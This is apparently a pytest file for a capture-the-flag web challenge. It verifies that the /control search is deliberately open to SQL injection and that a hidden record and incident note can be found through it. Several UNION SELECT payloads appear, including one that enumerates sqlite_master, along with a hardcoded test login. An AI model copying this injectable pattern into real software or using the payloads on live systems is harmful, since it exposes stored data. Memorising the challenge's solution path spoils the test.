"""Investigation and database discovery tests for ARCHIVE // 09 Phase 3."""
import sqlite3
import pytest


def test_sqli_exposes_database_information(client, auth):
    """Test 1: Verify SQL injection can extract relational data through search."""
    auth.login('archivist', 'archive2026')

    # UNION query extracting known columns
    sqli_payload = "xyz' UNION SELECT id, title, category FROM records WHERE id='REC-0101' --"
    response = client.get(f"/control?q={sqli_payload}")
    assert response.status_code == 200
    assert b"REC-0101" in response.data
    assert b"Primary Cooling Loop Thermal Gradient Scan" in response.data


def test_sqlite_master_discovery(client, auth):
    """Test 2: Verify sqlite_master can be discovered through the vulnerable search."""
    auth.login('archivist', 'archive2026')

    # Query sqlite_master schema
    sqli_payload = "xyz' UNION SELECT type, name, sql FROM sqlite_master WHERE type='table' --"
    response = client.get(f"/control?q={sqli_payload}")
    assert response.status_code == 200

    # Key database tables must be enumerated in schema results
    assert b"records" in response.data
    assert b"archive" in response.data
    assert b"incident_notes" in response.data
    assert b"system_events" in response.data
    assert b"exports" in response.data
    assert b"users" in response.data


def test_rec_0909_exists_and_subtle(client, auth, app):
    """Test 3: Verify REC-0909 exists with subtle attributes and is suppressed in normal search."""
    auth.login('archivist', 'archive2026')

    # Normal search for REC-0909 returns zero records
    normal_resp = client.get('/control?q=REC-0909')
    assert normal_resp.status_code == 200
    assert b"No Records Located" in normal_resp.data

    # Direct database verification
    with app.app_context():
        from app.database import get_db
        db = get_db()
        rec = db.execute("SELECT id, title, category, status FROM records WHERE id = 'REC-0909'").fetchone()
        assert rec is not None
        assert rec['id'] == 'REC-0909'
        assert rec['status'] == 'ARCHIVED'
        assert rec['category'] == 'DECOMMISSIONED'
        assert rec['title'] == '[LEGACY ENTRY - INDEX SUPPRESSED]'

    # Discovery via SQL injection
    sqli_payload = "xyz' UNION SELECT id, title, category FROM records WHERE id='REC-0909' --"
    sqli_resp = client.get(f"/control?q={sqli_payload}")
    assert sqli_resp.status_code == 200
    assert b"REC-0909" in sqli_resp.data
    assert b"[LEGACY ENTRY - INDEX SUPPRESSED]" in sqli_resp.data
    assert b"DECOMMISSIONED" in sqli_resp.data


def test_incident_note_exists(client, auth, app):
    """Test 4: Verify the incident note associated with REC-0909 contains reference ARC-7F19."""
    # Verify in database
    with app.app_context():
        from app.database import get_db
        db = get_db()
        note = db.execute(
            "SELECT author, content FROM incident_notes WHERE record_id = 'REC-0909'"
        ).fetchone()
        assert note is not None
        assert 'ARC-7F19' in note['content']
        assert 'V. Vance' in note['author']

    # Verify discovery through SQL injection
    auth.login('archivist', 'archive2026')
    sqli_payload = "xyz' UNION SELECT record_id, author, content FROM incident_notes WHERE record_id='REC-0909' --"
    sqli_resp = client.get(f"/control?q={sqli_payload}")
    assert sqli_resp.status_code == 200
    assert b"ARC-7F19" in sqli_resp.data
    assert b"V. Vance" in sqli_resp.data


def test_false_leads_exist(client, auth, app):
    """Test 5: Verify realistic false lead events exist in system_events."""
    expected_event_types = ['BLACKOUT', 'AUTH_CHANGE', 'BACKUP', 'MAINTENANCE', 'DECOMMISSION']

    with app.app_context():
        from app.database import get_db
        db = get_db()
        for ev_type in expected_event_types:
            count = db.execute(
                "SELECT COUNT(*) FROM system_events WHERE event_type = ?", (ev_type,)
            ).fetchone()[0]
            assert count > 0, f"Expected event type {ev_type} to exist in system_events"

    # Verify discovery through SQL injection
    auth.login('archivist', 'archive2026')
    sqli_payload = "xyz' UNION SELECT reference, event_type, details FROM system_events --"
    sqli_resp = client.get(f"/control?q={sqli_payload}")
    assert sqli_resp.status_code == 200
    for ev_type in expected_event_types:
        assert ev_type.encode() in sqli_resp.data


def test_flag_not_directly_obtainable(client, auth, app):
    """Test 6: Verify flag is NOT directly obtainable and no flag column exists."""
    auth.login('archivist', 'archive2026')

    # Attempting UNION SELECT flag... must fail with SQLite column error
    resp1 = client.get("/control?q=xyz' UNION SELECT flag, 2, 3 FROM records --")
    assert resp1.status_code == 200
    assert b"no such column: flag" in resp1.data or b"sqlite3.OperationalError" in resp1.data
    assert b"flag{" not in resp1.data.lower()
    assert b"owasp{" not in resp1.data.lower()
    assert b"ctf{" not in resp1.data.lower()

    # Verify no flag column exists in any database table
    with app.app_context():
        from app.database import get_db
        db = get_db()
        tables = [row[0] for row in db.execute("SELECT name FROM sqlite_master WHERE type='table'").fetchall()]
        for table in tables:
            columns = [col[1].lower() for col in db.execute(f"PRAGMA table_info({table})").fetchall()]
            assert 'flag' not in columns, f"Table {table} must not contain a flag column"

    # Verify anti-shortcuts: no /flag, /admin, /debug, /api/flag endpoints exist
    assert client.get('/flag').status_code == 404
    assert client.get('/admin').status_code == 404
    assert client.get('/debug').status_code == 404
    assert client.get('/api/flag').status_code == 404
